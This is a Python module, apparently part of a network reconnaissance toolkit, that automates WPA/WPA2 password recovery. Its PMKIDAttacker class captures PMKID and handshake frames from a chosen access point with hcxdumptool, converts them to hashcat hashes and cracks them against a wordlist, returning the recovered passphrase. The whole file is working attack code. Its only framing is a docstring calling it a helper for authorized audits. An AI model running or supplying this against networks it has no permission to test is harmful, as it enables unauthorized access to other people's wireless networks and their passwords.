"""PMKID capture/extract/crack helpers for authorized WiFi audits."""

from __future__ import annotations

import shutil
import subprocess
import time
from pathlib import Path
from typing import Callable, Optional


def _iface_exists(iface: str) -> bool:
    """Return True if the network interface exists in the OS."""
    try:
        result = subprocess.run(
            ["ip", "link", "show", iface],
            capture_output=True, text=True, timeout=5
        )
        return result.returncode == 0
    except Exception:
        return False


class PMKIDAttacker:
    def __init__(self, interface: str, bssid: str, output_dir: str = "output/pmkid"):
        self.interface  = interface
        self.bssid      = bssid.lower()
        self.output_dir = Path(output_dir)

    def _stem(self) -> Path:
        safe = self.bssid.replace(":", "")
        return self.output_dir / f"pmkid_{safe}_{int(time.time())}"

    def build_capture_command(self, pcapng_path: str) -> list[str]:
        cmd = [
            "hcxdumptool",
            "-i", self.interface,
            "-o", pcapng_path,
            "--enable_status=3",
        ]
        # Only add BSSID filter if bssid looks valid
        if self.bssid and len(self.bssid) == 17:
            cmd.append(f"--filterlist_ap={self.bssid}")
        return cmd

    def capture(self, timeout: int = 60, on_output: Optional[Callable[[str], None]] = None) -> str:
        """Capture PMKID/EAPOL frames.

        Raises:
            RuntimeError: if hcxdumptool not found or interface doesn't exist.
        """
        if not shutil.which("hcxdumptool"):
            raise RuntimeError("hcxdumptool not found. Install: sudo pacman -S hcxtools  or  apt install hcxtools")
        if not _iface_exists(self.interface):
            raise RuntimeError(
                f"Interface '{self.interface}' not found. "
                "Enable monitor mode first: netrecon wifi monitor --interface wlan0"
            )

        # Create output dir only when we're actually about to run
        self.output_dir.mkdir(parents=True, exist_ok=True)
        out = str(self._stem().with_suffix(".pcapng"))

        proc = subprocess.Popen(
            self.build_capture_command(out),
            stdout=subprocess.PIPE,
            stderr=subprocess.STDOUT,
            text=True,
            bufsize=1,
        )
        try:
            deadline = time.time() + timeout
            while proc.poll() is None and time.time() < deadline:
                line = proc.stdout.readline() if proc.stdout else ""
                if line and on_output:
                    on_output(line.rstrip())
                time.sleep(0.05)
        finally:
            if proc.poll() is None:
                proc.terminate()
                try:
                    proc.wait(timeout=5)
                except subprocess.TimeoutExpired:
                    proc.kill()

        # Verify the capture file was actually written
        pcapng = Path(out)
        if not pcapng.exists() or pcapng.stat().st_size == 0:
            raise RuntimeError(
                f"Capture file was not created: {out}\n"
                "Possible causes:\n"
                "  • Interface is not in monitor mode\n"
                "  • BSSID is not nearby / out of range\n"
                "  • hcxdumptool exited immediately (check interface name)"
            )
        return out

    def build_extract_command(self, pcapng_path: str, hash_file: str) -> list[str]:
        return ["hcxpcapngtool", pcapng_path, "-o", hash_file]

    def extract_hash(self, pcapng_path: str) -> str:
        """Extract PMKID/EAPOL hash from a pcapng file.

        Raises:
            RuntimeError: if pcapng does not exist or hash extraction fails.
        """
        if not shutil.which("hcxpcapngtool"):
            raise RuntimeError("hcxpcapngtool not found. Install hcxtools.")

        # Guard: pcapng must actually exist before we try to convert it
        if not Path(pcapng_path).exists():
            raise RuntimeError(
                f"pcapng file not found: {pcapng_path}\n"
                "The capture may have failed. Check interface and monitor mode."
            )

        hash_file = str(Path(pcapng_path).with_suffix(".22000.hash"))
        result = subprocess.run(
            self.build_extract_command(pcapng_path, hash_file),
            capture_output=True, text=True
        )

        if Path(hash_file).exists() and Path(hash_file).read_text(errors="ignore").strip():
            return hash_file

        # Try legacy 16800 format
        legacy = str(Path(pcapng_path).with_suffix(".16800.hash"))
        subprocess.run(["hcxpcapngtool", pcapng_path, "-k", legacy], capture_output=True)
        if Path(legacy).exists() and Path(legacy).read_text(errors="ignore").strip():
            return legacy

        raise RuntimeError(
            "No PMKID or EAPOL hash found in capture.\n"
            "The AP may not have sent a PMKID. Try a longer capture timeout, "
            "or wait for a client to connect (EAPOL 4-way handshake)."
        )

    def build_crack_command(self, hash_file: str, wordlist: str, mode: str = "22000") -> list[str]:
        return ["hashcat", "-m", mode, hash_file, wordlist, "--force"]

    def crack(self, hash_file: str, wordlist: str,
              on_output: Optional[Callable[[str], None]] = None) -> Optional[str]:
        if not shutil.which("hashcat"):
            raise RuntimeError("hashcat not found.")
        mode = "16800" if "16800" in Path(hash_file).name else "22000"
        proc = subprocess.Popen(
            self.build_crack_command(hash_file, wordlist, mode),
            stdout=subprocess.PIPE,
            stderr=subprocess.STDOUT,
            text=True,
            bufsize=1,
        )
        for line in proc.stdout or []:
            if on_output:
                on_output(line.rstrip())
        proc.wait()
        shown = subprocess.run(
            ["hashcat", "-m", mode, hash_file, wordlist, "--show"],
            capture_output=True, text=True,
        )
        return parse_hashcat_password(shown.stdout)


def parse_hashcat_password(output: str) -> Optional[str]:
    for line in output.splitlines():
        if ":" in line:
            pwd = line.rsplit(":", 1)[-1].strip()
            if pwd:
                return pwd
    return None
